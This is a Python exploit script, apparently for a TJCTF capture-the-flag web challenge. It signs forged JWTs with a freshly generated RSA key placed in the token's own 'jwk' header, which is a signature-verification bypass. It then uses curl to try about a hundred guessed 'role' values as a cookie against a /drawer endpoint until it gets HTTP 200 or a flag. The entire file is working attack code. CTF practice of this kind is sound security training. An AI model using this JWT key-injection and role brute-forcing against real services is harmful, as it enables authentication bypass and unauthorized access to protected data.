#!/usr/bin/env python3
"""Massive role + structure brute on /drawer."""
import base64, json, subprocess, sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

def make(payload):
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    h_b64 = b64url(h); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

def test(token, path='/drawer'):
    r = subprocess.run(['curl','-sL','-m','8','-w','%{http_code}', f'https://paper-trail-f50b12dac0fe793c.tjc.tf{path}','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    # Last 3 chars are HTTP code
    body = r.stdout[:-3]
    code = r.stdout[-3:]
    return code, body

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"X",
        "iat":1779007434,"nbf":1779007434,"exp":1799999999}

ROLES = [
    # Theme-specific
    'below-ledger','below_ledger','below the ledger','below-the-ledger',
    'ledger','ledger-line','ledger-officer','ledger_officer',
    'drawer','drawer-open','drawer_open','drawer-admin',
    'paper-trail','paper_trail','papertrail',
    'sublevel-7','sublevel_7','sublevel','below',
    'window-b','window_b','intake-b',
    'vault','vault-keeper','vault_keeper','vaultkeeper',
    'recordsmith','records-officer','records_officer','record-keeper',
    # Generic
    'admin','administrator','staff','manager','officer','clerk','supervisor',
    'auditor','inspector','keeper','curator','archivist','librarian',
    'owner','root','superuser','god','wizard','sudo',
    # Less obvious
    'janitor','maintenance','technician','engineer','developer','sysop',
    'researcher','analyst','scientist','operator','agent','controller',
    # Quirky
    'bigwig','boss','chief','head','master','overlord','warden',
    'security','guard','watchman','sentinel','agent',
    # Numeric levels
    'level-1','level-2','level-7','level-9','level7','7','9','99','255',
    # Plurals
    'admins','staffs','clerks','keepers',
    # Compound
    'vault-admin','vault-clerk','vault-staff','records-admin','records-staff',
    'drawer-admin','drawer-staff','drawer-clerk',
    # Format variants
    'Admin','ADMIN','VAULT','Vault-Keeper','vault.keeper',
    'visitor!','visitor.admin','visitor+admin','visitor;admin',
    # Permission-like
    'read','write','read-write','full','full-access','all-access',
    # Stuff that might be in the source
    'office-admin','office-staff','desk-admin','front-desk-admin',
]

print(f'Testing {len(ROLES)} role values...')
for r in ROLES:
    p = dict(base); p['role'] = r
    code, body = test(make(p))
    if code == '200':
        print(f'  *** role={r!r}: HTTP 200 ***')
        print(body[:2000])
        sys.exit(0)
    if 'tjctf{' in body:
        print(f'  *** role={r!r}: FLAG ***')
        print(body[:2000])
        sys.exit(0)
print('No role granted access. Trying without role field...')
p = dict(base); p.pop('role', None)
code, body = test(make(p))
print(f'no-role: code={code}')
print(body[:500] if 'panel' in body else '')
